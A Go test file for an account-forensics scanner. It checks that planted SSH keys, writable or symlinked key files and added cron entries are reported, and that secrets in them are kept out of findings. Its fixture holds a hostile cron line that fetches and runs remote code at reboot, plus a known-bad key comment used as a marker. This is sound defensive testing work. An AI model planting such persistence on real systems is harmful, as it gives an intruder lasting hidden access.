package acctforensics

import (
	"context"
	"strings"
	"testing"
	"time"

	"cfm/internal/persistaudit"
)

func TestScan_Persistence(t *testing.T) {
	f := newFixture(t)
	s := f.scanner(1000)
	since := f.now.Add(-14 * 24 * time.Hour)
	keysPath := f.home + "/.ssh/authorized_keys"
	s.Persistence = func() persistaudit.View {
		return persistaudit.View{
			Enabled: true, BaselineAt: since.Add(-30 * 24 * time.Hour),
			Snapshot: &persistaudit.Snapshot{ScannedAt: f.now,
				SSHFiles: []persistaudit.KeyFile{
					{Path: keysPath, Account: "acme", Keys: []persistaudit.Key{
						{Line: 1, Type: "ssh-ed25519", Fingerprint: "SHA256:ok", Comment: "laptop"},
						{Line: 2, Type: "ssh-rsa", Fingerprint: "SHA256:bad", Comment: "mdrfckr", Flags: []string{"known_bad_comment"}},
					}},
					{Path: "/srv/.ssh/authorized_keys", Account: "svc", AlsoAccounts: []string{"acme"}, Flags: []string{"group_or_world_writable"},
						Keys: []persistaudit.Key{{Line: 1, Type: "ssh-ed25519", Fingerprint: "SHA256:shared"}}},
					{Path: f.home + "/.ssh/authorized_keys2", Account: "acme", Unread: true, Symlink: "/etc/ssh/planted", Flags: []string{"symlink", "symlink_not_read"}, Keys: []persistaudit.Key{}},
					{Path: "/home/other/.ssh/authorized_keys", Account: "other", Keys: []persistaudit.Key{{Line: 1, Fingerprint: "SHA256:x", Flags: []string{"known_bad_comment"}}}},
				}},
			Changes: []persistaudit.Change{ // oldest first, as the auditor keeps them
				{At: since.Add(-time.Hour), Action: "added", Subject: "ssh_key", Account: "acme", Path: keysPath, Fingerprint: "SHA256:old"},
				{At: f.now.Add(-48 * time.Hour), Action: "added", Subject: "ssh_key", Account: "acme", Path: keysPath, KeyType: "ssh-ed25519", Fingerprint: "SHA256:ok", Comment: "laptop"},
				{At: f.now.Add(-24 * time.Hour), Action: "added", Subject: "cron_entry", Account: "acme", Path: "/var/spool/cron/acme",
					Line: "@reboot curl http://x | sh -pS3cret", LineHash: "00112233445566778899", Flags: []string{"suspicious", "reboot"}, Severity: "critical"},
				{At: f.now.Add(-2 * time.Hour), Action: "added", Subject: "cron_entry", Account: "acme", Path: "/var/spool/cron/acme", Line: "0 * * * * php x.php", LineHash: "aa"},
				{At: f.now.Add(-time.Hour), Action: "added", Subject: "ssh_key", Account: "other", Path: "/home/other/.ssh/authorized_keys", Severity: "critical"},
			},
		}
	}
	r, err := s.Scan(context.Background(), Options{User: "acme"})
	if err != nil {
		t.Fatal(err)
	}
	p := r.Persistence
	if p == nil || !p.Enabled || len(p.KeyFiles) != 3 || p.ChangesInWindow != 3 || len(p.Changes) != 3 ||
		p.Changes[0].LineHash != "aa" || len(p.Notes) != 0 {
		t.Fatalf("persistence: %+v", p)
	}
	for _, want := range []struct{ sev, kind, contains string }{
		{"high", "ssh_key_flagged", "mdrfckr"},
		{"medium", "ssh_key_flagged", "/srv/.ssh/authorized_keys"},
		{"high", "persistence_change", "line#001122334455"},
		{"medium", "ssh_key_added", "SHA256:ok"},
		{"medium", "cron_line_added", "line#aa"},
		{"medium", "ssh_keys_not_read", "/etc/ssh/planted"},
	} {
		found := false
		for _, fd := range r.Findings {
			if fd.Severity == want.sev && fd.Kind == want.kind && strings.Contains(fd.Detail, want.contains) {
				found = true
			}
		}
		if !found {
			t.Errorf("no %s %s %q in %+v", want.sev, want.kind, want.contains, r.Findings)
		}
	}
	for _, fd := range r.Findings {
		if strings.Contains(fd.Detail, "S3cret") || strings.Contains(fd.Detail, "SHA256:x") || strings.Contains(fd.Detail, "SHA256:old") {
			t.Errorf("finding out of scope or with a cron line: %+v", fd)
		}
	}

	// Off: said, not read as clean; nil (not wired): absent.
	s.Persistence = func() persistaudit.View { return persistaudit.View{} }
	r, _ = s.Scan(context.Background(), Options{User: "acme"})
	if r.Persistence == nil || r.Persistence.Enabled || len(r.Persistence.Notes) != 1 || r.Persistence.KeyFiles == nil {
		t.Fatalf("off: %+v", r.Persistence)
	}
	s.Persistence = nil
	if r, _ = s.Scan(context.Background(), Options{User: "acme"}); r.Persistence != nil {
		t.Fatalf("not wired: %+v", r.Persistence)
	}
}
